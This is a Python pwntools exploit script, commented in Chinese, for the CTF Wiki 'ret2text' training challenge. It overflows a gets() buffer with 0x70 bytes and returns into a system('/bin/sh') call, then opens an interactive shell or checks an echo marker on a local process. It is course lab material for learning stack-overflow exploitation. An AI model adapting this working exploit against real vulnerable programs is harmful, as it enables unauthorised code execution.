#!/usr/bin/env python3
"""阶段 1：ret2text 本地复现脚本（仅针对课程 CTF Wiki 题目）。

题目来源：
    https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow/ret2text/bamboofox-ret2text
    SHA-256: edf54bc12bb24c98527541034f447569b432e49433f386ec066b9c8b9435e2c5

关键常量均来自本仓库 cases/ret2text/analysis.md 中的静态分析与 GDB 实测：
    - 缓冲区 s 位于 ebp-0x6c（gdb: ebp - eax = 0x6c，断点 0x080486ae）
    - main 保存的返回地址位于 ebp+4，因此覆盖距离为 0x6c + 4 = 0x70
    - 0x0804863a 是 secure() 内部调用 system("/bin/sh") 的代码入口
      （mov dword ptr [esp], 0x8048763; call system@plt）

本脚本只启动本地题目进程，不连接任何外部服务。
"""

from __future__ import annotations

import argparse
import sys
from pathlib import Path

from pwn import ELF, context, p32, process

CASE_DIR = Path(__file__).resolve().parent
DEFAULT_TARGET = CASE_DIR / "target" / "ret2text"

# --- 题目常量（来源见模块文档与 analysis.md） ---
BUF_TO_SAVED_EBP = 0x6C  # s 到保存的 ebp 的距离
RET_OFFSET = BUF_TO_SAVED_EBP + 4  # 覆盖到 main 返回地址的填充长度 = 0x70
TARGET_ADDR = 0x0804863A  # secure+0x3d: system("/bin/sh") 调用点


def build_payload() -> bytes:
    """返回真正发送的原始字节，而不是十六进制文本。"""
    return b"A" * RET_OFFSET + p32(TARGET_ADDR)


def wait_for(io, needle: bytes, timeout: float, what: str) -> bool:
    """等待指定输出，区分超时、EOF 与其他异常，避免直接抛 traceback。"""
    try:
        data = io.recvuntil(needle, timeout=timeout)
    except EOFError:
        print(f"[!] 进程在等待{what}时意外结束（EOF）", file=sys.stderr)
        return False
    except Exception as exc:  # pwntools 的管道/超时异常
        print(f"[!] 等待{what}时出错：{exc}", file=sys.stderr)
        return False
    if needle not in data:
        print(f"[!] 等待{what}超时（{timeout}s）", file=sys.stderr)
        return False
    return True


def run_check(io, timeout: float) -> bool:
    """向获得的 shell 发送可观察的命令，并核对输出。

    调用前必须已经收到 gets 之后的 printf 输出，以确认 payload 已被 gets
    消费。否则命令可能随 payload 一起被 gets 的 stdio 缓冲预读
    （strace 实测：read(0, "AAA\nBBBB\n", 4096) 一次读入两行），导致
    system("/bin/sh") 启动后看不到该命令。
    """
    marker = b"STAGE1_OK_42"
    io.sendline(b"echo STAGE1_OK_$((40 + 2))")
    try:
        out = io.recvuntil(marker, timeout=timeout)
    except EOFError:
        print("[!] shell 在返回标记前结束（EOF）", file=sys.stderr)
        return False
    except Exception as exc:
        print(f"[!] 读取 shell 输出时出错：{exc}", file=sys.stderr)
        return False
    if marker not in out:
        print(f"[!] 未在 {timeout}s 内看到 {marker.decode()}", file=sys.stderr)
        return False
    io.sendline(b"exit")
    return True


def main() -> int:
    parser = argparse.ArgumentParser(description="ret2text 本地复现（阶段 1）")
    parser.add_argument(
        "--target",
        type=Path,
        default=DEFAULT_TARGET,
        help=f"题目二进制路径（默认：{DEFAULT_TARGET}）",
    )
    parser.add_argument(
        "--check",
        action="store_true",
        help="非交互模式：在获得的 shell 中执行 echo 并核对标记",
    )
    parser.add_argument(
        "--timeout", type=float, default=5.0, help="接收输出超时秒数（默认 5）"
    )
    args = parser.parse_args()

    target = args.target.resolve()
    if not target.is_file():
        print(f"[!] 未找到题目文件：{target}", file=sys.stderr)
        print(
            "[!] 请按 analysis.md 的“题目获取”一节下载，并核对 SHA-256。",
            file=sys.stderr,
        )
        return 2

    try:
        context.binary = ELF(str(target), checksec=False)
    except Exception as exc:
        print(f"[!] 无法解析 ELF：{exc}", file=sys.stderr)
        return 2
    context.log_level = "info"
    if context.binary.arch != "i386":
        print(f"[!] 预期 i386，实际为 {context.binary.arch}", file=sys.stderr)
        return 2

    payload = build_payload()
    assert len(payload) == RET_OFFSET + 4

    try:
        io = process([str(target)])
    except Exception as exc:
        print(f"[!] 启动本地题目进程失败：{exc}", file=sys.stderr)
        return 1

    try:
        if not wait_for(io, b"do you know anything?", args.timeout, "题目 banner"):
            return 1
        io.sendline(payload)

        if args.check:
            # gets 之后的 printf 输出出现，说明 payload 已被读走，控制流即将
            # 返回并进入 system("/bin/sh")；此时再发送命令不会被 stdio 预读。
            if not wait_for(io, b"next time", args.timeout, "gets 之后的输出"):
                return 1
            if run_check(io, args.timeout):
                print("[+] 验证通过：本地题目进程执行了 echo STAGE1_OK_42")
                return 0
            print(
                '[!] 验证失败：未确认控制流进入 system("/bin/sh")',
                file=sys.stderr,
            )
            return 1

        io.interactive()
        return 0
    finally:
        io.close()


if __name__ == "__main__":
    raise SystemExit(main())
